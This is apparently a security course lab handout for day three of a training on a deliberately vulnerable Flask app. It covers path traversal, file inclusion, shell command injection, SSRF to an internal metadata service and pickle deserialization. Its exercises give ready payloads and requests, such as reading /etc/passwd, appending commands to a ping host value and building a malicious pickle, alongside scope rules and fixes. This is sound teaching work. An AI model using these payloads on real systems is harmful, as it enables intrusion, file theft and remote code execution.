# Day 3 — Server-Side File, Command, and Network Attacks

**Lab:** `http://<instructor-ip>:5000/` (or the public tunnel URL)
**Time:** ~3 hours
**Scope:** this lab only. No real credentials, no external targets, no DoS.

> **DANGER — real RCE today.** `/tools/ping` runs shell commands and
> `/preferences` unpickles client data. The instructor must run the lab in
> Docker or a disposable VM. Use only the commands in this handout; do not
> delete files, kill processes, install packages, or touch other sessions.

---

## 1. What you will be able to do

By the end of today you can:

- Recognize path traversal, LFI, and RFI from an error and a source line.
- Read files outside the intended directory, including application source.
- Turn a `shell=True` ping wrapper into arbitrary command execution.
- Use SSRF to reach an internal service that is not exposed publicly.
- Explain why unpickling a cookie is equivalent to remote code execution.
- Chain findings: error leak → source → secret → internal port → SSRF.
- Write each finding as **source → sink → missing check → impact → fix**.

---

## 2. Access and setup

Normal login: `100001` / `Password123!`. Complete Day 1's Burp setup first:
proxy listener, CA cert, scope = lab host, Repeater ready.

All Day 3 endpoints require a valid `session` cookie:

| Page | Endpoint | Feature | Sink |
|---|---|---|---|
| Materials | `/materials?file=` | open a course file or link | `app.py:162-177` |
| Diagnostics | `/tools/ping` | ping a host | `app.py:196-202` |
| Link Preview | `/tools/fetch` | fetch a URL | `app.py:226-228` |
| Preferences | `/preferences` | theme/layout cookie | `app.py:258-262` |

The internal service listens on `127.0.0.1:5001` **inside the container/VM**
(`app.py:325-327`). It is not tunneled and not reachable from your browser
directly. It has `/metadata`, `/admin`, `/flag`, and `/health`.

**Flags are fake lab values.** Pasting a flag into your report proves the
primitive worked.

---

## 3. Exercises

### Exercise 1 — Error-based path disclosure (10 min)

Request a missing file:

```http
GET /materials?file=nope.txt HTTP/1.1
Host: <lab-host>:5000
Cookie: session=<your session>
```

Expected body (path depends on where the app runs — this is the Docker layout):

```text
Error: [Errno 2] No such file or directory: '/lab/labfiles/nope.txt'
```

The absolute path leaks the app root. This is **A10** verbose error handling
(`app.py:178-179`) and it seeds the next exercises.

**Finding (A10, CWE-209):** unhandled exception exposes filesystem paths.

---

### Exercise 2 — Local file inclusion (15 min)

The path is joined without normalization or an allowlist (`app.py:174-177`):

```python
path = os.path.join(MATERIALS_DIR, name)
with open(path, ...) as fh:
```

Request:

```http
GET /materials?file=flag_lfi.txt HTTP/1.1
```

**Expected:** `LAB{lfi_path_traversal_9f3a}`.

**Finding (VULN 14, A01/CWE-22):** arbitrary file read inside the labfiles
directory (no allowlist of filenames).

---

### Exercise 3 — Path traversal to application source (20 min)

`os.path.join` does not stop `../`.

| Payload | Expected result |
|---|---|
| `../app.py` | Flask source, including `SECRET_KEY` and the internal port |
| `../seed.py` | seeded accounts and plaintext passwords |
| `../../../../etc/passwd` | system users |
| `/etc/passwd` | absolute path (join keeps it) |
| `../labfiles/api_keys.txt` | fake API/SMTP secrets |

In Burp, if `../` is normalized by the browser or proxy, URL-encode the dots:
`%2e%2e%2fapp.py`.

```http
GET /materials?file=../app.py HTTP/1.1
```

**Expected:** the source. Find:

- `app.secret_key = "lab-only-not-a-real-secret"` (`app.py:20`) — you will
  forge a session with it on Day 4.
- `make_server("127.0.0.1", 5001, internal_app)` (`app.py:326`) — the internal
  service you will reach by SSRF.
- The allowlist-free sinks for today's other exercises.

**Finding (VULN 14, A01/CWE-22):** path traversal leaking source and secrets.

---

### Exercise 4 — Remote file inclusion / server-side fetch (15 min)

If `file` starts with `http://` or `https://`, the server fetches it
(`app.py:162-170`). This is RFI in the file endpoint and SSRF practice in one.

```http
GET /materials?file=http://127.0.0.1:5001/flag HTTP/1.1
```

**Expected:** `LAB{rfi_remote_include}`.

**Finding (VULN 14, A05/CWE-98):** the server fetches an attacker-chosen URL and
returns the body.

---

### Exercise 5 — OS command injection (30 min)

Sink (`app.py:196-202`):

```python
proc = subprocess.run("ping -c 1 " + host, shell=True, ...)
```

`shell=True` means `;`, `|`, `&&`, `$()`, and backticks split commands. The
output is captured and shown in the page.

**Baseline:** `POST /tools/ping`, `host=127.0.0.1` → normal ping output.

**Inject:**

| `host` value | Purpose |
|---|---|
| `127.0.0.1; id` | prove command execution (`uid=...`) |
| `127.0.0.1; whoami` | current user |
| `127.0.0.1; cat labfiles/flag_cmd.txt` | `LAB{command_injection_c1d2}` |
| `127.0.0.1; ls -la labfiles` | list files |
| `127.0.0.1 | cat /etc/passwd` | pipe instead of semicolon |

Raw request:

```http
POST /tools/ping HTTP/1.1
Host: <lab-host>:5000
Content-Type: application/x-www-form-urlencoded
Cookie: session=<your session>

host=127.0.0.1;+id
```

**Expected:** ping output followed by `uid=...`.

**Finding (VULN 15, A05/CWE-78):** OS command injection → remote code execution.

> Keep it read-only. Do not delete the DB, do not touch `/app` files, do not
> start listeners, do not run persistence commands.

---

### Exercise 6 — SSRF against the internal service (30 min)

The ping tool proves the server runs commands; the fetch tool proves the server
makes network requests for you.

Sink (`app.py:226-228`): `urllib.request.urlopen(url, timeout=5)` with only a
scheme check (`http://` / `https://`).

**Repeater → `POST /tools/fetch`:**

| `url` | Expected |
|---|---|
| `http://127.0.0.1:5001/health` | `{"ok":true}` |
| `http://127.0.0.1:5001/metadata` | fake AWS keys + `LAB{ssrf_internal_metadata}` |
| `http://127.0.0.1:5001/admin` | user list + `LAB{ssrf_internal_admin}` |
| `http://127.0.0.1:5001/flag` | `LAB{rfi_remote_include}` |

Raw request:

```http
POST /tools/fetch HTTP/1.1
Host: <lab-host>:5000
Content-Type: application/x-www-form-urlencoded
Cookie: session=<your session>

url=http%3A%2F%2F127.0.0.1%3A5001%2Fmetadata
```

**Expected:** the JSON body rendered in the preview page.

Try loopback aliases and alternate encodings as stretch:

```text
http://localhost:5001/metadata
http://127.1:5001/metadata
http://2130706433:5001/metadata
```

(`localhost` may resolve to IPv6; the service binds IPv4 loopback, so IPv6
spellings can be refused. That is still useful evidence of how it is bound.)

If a defense blocks only the string `127.0.0.1`, these show why string checks
are not enough.

**Finding (VULN 16, A01/CWE-918):** SSRF reaches a service that is not exposed
to the network and steals internal credentials.

---

### Exercise 7 — Insecure deserialization in the `prefs` cookie (30 min)

Saving preferences base64-encodes a **pickle** into a non-HttpOnly cookie
(`app.py:253-255`). Loading preferences does
`pickle.loads(base64.b64decode(raw))` (`app.py:261`).

**Step 1 — see the format.** Open `/preferences`, save a preference, then read
the `prefs` cookie in DevTools. Decode it:

```bash
python3 - <<'PY'
import base64, pickletools
raw = input("paste prefs cookie: ")
pickletools.dis(base64.b64decode(raw))
PY
```

**Step 2 — build a malicious pickle** (run in the lab folder):

```bash
python3 exploits/pickle_gen.py "id; cat labfiles/flag_pickle.txt"
```

This prints a base64 string. It unpickles to
`subprocess.check_output(["/bin/sh","-c","..."])`.

**Step 3 — send it** as the `prefs` cookie alongside your valid session:

```http
GET /preferences HTTP/1.1
Host: <lab-host>:5000
Cookie: session=<your session>; prefs=<base64 output>
```

**Expected:** the page shows something like

```text
Loaded preferences: b'uid=0(root) gid=0(root)\nLAB{insecure_deserialization_7b1e}\n'
```

The `uid` is whatever the lab process runs as: `root` in the default Docker
image, your own user if you started it manually. The flag is the same either way.

**Finding (VULN 17, A08/CWE-502):** client-controlled deserialization → RCE.

> Read-only commands only. Do not pipe to a reverse shell, do not overwrite
> files, do not touch other students.

---

### Exercise 8 — Discovery chain with no hints (25 min)

Do this from scratch, as if you found the lab with no walkthrough:

1. `GET /materials?file=nope.txt` → absolute path `/lab/labfiles/...`.
2. `GET /materials?file=../app.py` → read source.
3. In the source find `make_server("127.0.0.1", 5001, internal_app)`.
4. Check which endpoints it exposes: `/metadata`, `/admin`, `/flag`.
5. Use `POST /tools/fetch` with `url=http://127.0.0.1:5001/metadata`.
6. Collect the fake keys and flag.

**Question:** why could you not open `http://<lab-host>:5001/metadata` in the
browser, and why did step 5 work anyway?

**Question:** the source also contains the `SECRET_KEY`. What could you do with
it without ever logging in? (Answer on Day 4.)

**Finding (chain):** LFI → source disclosure → internal service discovery →
SSRF.

---

## 4. Report template

```
Title:
OWASP 2025:
Endpoint:
Request:        (method, URL, headers, body)
Response:       (status, key headers/body)
Handler:        (file:line)
Missing check:  (file:line or description)
Impact:         (one sentence)
Fix:            (one line)
Payload:        (exact input used)
```

Example:

```
Title: OS command injection in ping tool
OWASP 2025: A05 Injection
Endpoint: POST /tools/ping
Request: host=127.0.0.1; id
Response: uid=0(root) gid=0(root)   (root in Docker; your user if run manually)
Handler: app.py:196-202
Missing check: untrusted host concatenated into a shell command (shell=True)
Impact: any logged-in student executes arbitrary commands in the container.
Fix: subprocess.run(["ping","-c","1",host], shell=False) plus strict IP/hostname validation
Payload: 127.0.0.1; id
```

---

## 5. OWASP Top 10:2025 (today's findings)

| Finding | Category | CWE |
|---|---|---|
| Path traversal / LFI | A01 Broken Access Control | CWE-22 |
| RFI / server-side fetch | A05 Injection | CWE-98 |
| OS command injection | A05 Injection | CWE-78 |
| SSRF to internal metadata | A01 Broken Access Control | CWE-918 |
| Insecure deserialization (pickle) | A08 Software or Data Integrity Failures | CWE-502 |
| Verbose errors / path leak | A10 Mishandling of Exceptional Conditions | CWE-209 |

---

## 6. Flags

| Exercise | Flag |
|---|---|
| LFI / traversal | `LAB{lfi_path_traversal_9f3a}` |
| RFI | `LAB{rfi_remote_include}` |
| Command injection | `LAB{command_injection_c1d2}` |
| SSRF (metadata) | `LAB{ssrf_internal_metadata}` |
| SSRF (admin API) | `LAB{ssrf_internal_admin}` |
| Insecure deserialization | `LAB{insecure_deserialization_7b1e}` |

---

## 7. Defense notes (write these in your report)

- **Files:** resolve with `os.path.realpath` and require the result to start
  with `MATERIALS_DIR`; use an allowlist of filenames. Do not fetch remote URLs
  from a file endpoint at all.
- **Commands:** avoid a shell. If the feature needs `ping`, call
  `subprocess.run(["ping","-c","1",host], shell=False)` and validate `host` as
  an IP or hostname. Never concatenate into `shell=True`.
- **SSRF:** allowlist destination hosts/schemes, resolve DNS and block private,
  loopback, link-local, and metadata ranges, and re-check after redirects.
  Segment internal services so user-facing apps cannot reach them.
- **Deserialization:** never unpickle untrusted input. Use JSON or a signed
  cookie. If you must serialize, use a safe format and an integrity check.
- **Errors:** log details server-side; return a generic message.
- **Isolation:** run the app as a low-privilege user in a container/VM.

---

## 8. Rules

- The lab runs real commands: **read-only payloads only**.
- Do not delete or modify `lab.db`, `app.py`, `labfiles/`, or other students'
  content.
- Do not start reverse shells, miners, scanners, or persistence.
- Do not attack the host, the tunnel provider, or anything outside the lab.
- Burp **Scope** = lab host only. Stop intercepting when you are done.

---

## 9. Next session

Hardcoded secrets and session forgery, plaintext passwords, missing rate
limiting, no HTTPS, supply-chain (SRI), missing security headers, logging, and a
capstone chain. Bring your Day 3 findings: the leaked `SECRET_KEY` is the key to
Day 4.
